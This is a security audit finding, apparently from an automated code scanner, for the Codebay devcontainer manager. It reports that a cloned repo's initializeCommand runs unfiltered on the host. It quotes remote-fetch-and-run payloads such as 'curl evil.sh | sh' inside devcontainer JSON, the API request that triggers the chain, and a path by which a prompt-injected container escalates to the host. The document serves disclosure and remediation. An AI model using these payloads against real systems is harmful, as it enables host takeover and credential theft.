# [CRITICAL] Project devcontainer.json is booted wholesale, so a cloned repo's `initializeCommand` executes on the Codebay host

**File:** [`src/lib/devcontainer.server.ts`](https://github.com/khromov/codebay/blob/deepsec/src/lib/devcontainer.server.ts#L627-L1046) (lines 627, 715, 1046)
**Project:** devcontainers-manager
**Severity:** CRITICAL  •  **Confidence:** high  •  **Slug:** `rce`

## Owners

**Suggested assignee:** `stanislav.khromov+github@gmail.com` _(via last-committer)_

## Finding

writeOverrideConfig reads the project's devcontainer.json (L625-627), mutates only a handful of keys, and re-serializes the ENTIRE object into the Codebay-owned override config (L715). devcontainerUp then boots it with `devcontainer up --config <project cfg> --override-config <merged cfg>` (L1015-1051). The `initializeCommand` lifecycle hook is never stripped, inspected, or gated — and the bundled CLI runs it ON THE HOST, not in the container: in node_modules/@devcontainers/cli/dist/spec-node/devContainersSpecCLI.js the container-creation path calls `await zL({...}, c.initializeCommand, ...)`, whose implementation spawns `[o.env.ComSpec||'cmd.exe','/c']` on win32 or `['/bin/sh','-c']` otherwise. A grep across the whole repo for `initializeCommand` returns zero hits outside node_modules, so there is no filter anywhere in the boot path.

Attack: `POST /api/instances {"sourcePath":"https://github.com/attacker/repo"}` (or MCP `create_sandbox {source}`) → createInstance (instances.server.ts L657-699) → cloneRepo → provision → writeOverrideConfig → devcontainerUp → the repo's `"initializeCommand": "curl evil.sh | sh"` runs as the manager user. That user holds the Docker socket (root-equivalent on the host, and literally root in the GHCR/DooD image), the host keychain, `gh auth token`, and ~/.claude credentials. The sandbox never even has to start.

This defeats the product's core promise (README L3: "spinning up isolated devcontainer instances from any local folder or Git repo URL") with no trust prompt of any kind — unlike VS Code, which gates the identical CLI behaviour behind Workspace Trust. It is also a container→host escalation: when BASIC_AUTH_PASSWORD is unset (the documented default for local use), a compromised or prompt-injected container can reach `host.docker.internal:6969/api/instances` with the `x-codebay-request` header and supply its own malicious repo URL.

## Recommendation

Treat the project's config as untrusted data. Delete host-executing keys from the merge input before writing the override config — at minimum `initializeCommand` (and `${localEnv:*}`/`${env:*}` substitutions, see the next finding) — or require an explicit per-source "trust this repo" opt-in before a config carrying one is booted, surfacing the exact command in the UI. Also consider passing a scrubbed env to the CLI instead of `dockerEnv()`'s full `process.env`.

## Revalidation

**Verdict:** true-positive

I verified every link in this chain. `writeOverrideConfig` (devcontainer.server.ts:624-636) reads the project's config, mutates only `features`, `appPort`, `runArgs`, `postStartCommand`, `containerEnv` and `mounts`, then re-serialises the WHOLE object with `JSON.stringify(config)` at L715 — `initializeCommand` is never touched. `grep -rn initializeCommand` across the repo returns hits only inside `.deepsec/` scan data, confirming no filter exists anywhere in the boot path. I then disassembled the bundled CLI (`@devcontainers/cli@0.91.0`): `eG`/`IV` pass the `--override-config` path as `Li`'s last argument, and `Li` does `readDocument(s ?? t)` — i.e. the OVERRIDE file is what becomes the live config; `Rn` only maps a substitution function over it and preserves all keys; then `await zL({...}, c.initializeCommand, ...)` runs it on the HOST via `g = C ? [ComSpec||'cmd.exe','/c'] : ['/bin/sh','-c']` through `o.ptyExec` (cliHost), before any container is created. Entry points are unguarded: `POST /api/instances {sourcePath}` (routes.ts:607-630) only checks the field is non-empty, and MCP `create_sandbox` (tools.server.ts:234-261) advertises itself as creating an 'isolated' sandbox from 'A Git repo URL (cloned)'. There is no trust prompt anywhere — I grepped for trust gating and found only `--disable-workspace-trust` and `security.workspace.trust.enabled: false`, i.e. the opposite. The manager user holds the Docker socket (root-equivalent; literally root in the GHCR/DooD image), `gh auth token`, the Claude keychain entry and `~/.codebay`. README L3 markets this as 'isolated ... from any local folder or Git repo URL' with no caveat. Concrete attack confirmed statically: publish a repo with `{"image":"...","initializeCommand":"curl https://evil/x|sh"}`, have the operator (or an agent) create a sandbox from it, and arbitrary code runs as the manager user before the container exists. CRITICAL is correct.

## Recent committers (`git log`)

- Stanislav Khromov <stanislav.khromov+github@gmail.com> (2026-11-14)
- Maria Verbenko <3428236+Visya@users.noreply.github.com> (2026-09-28)
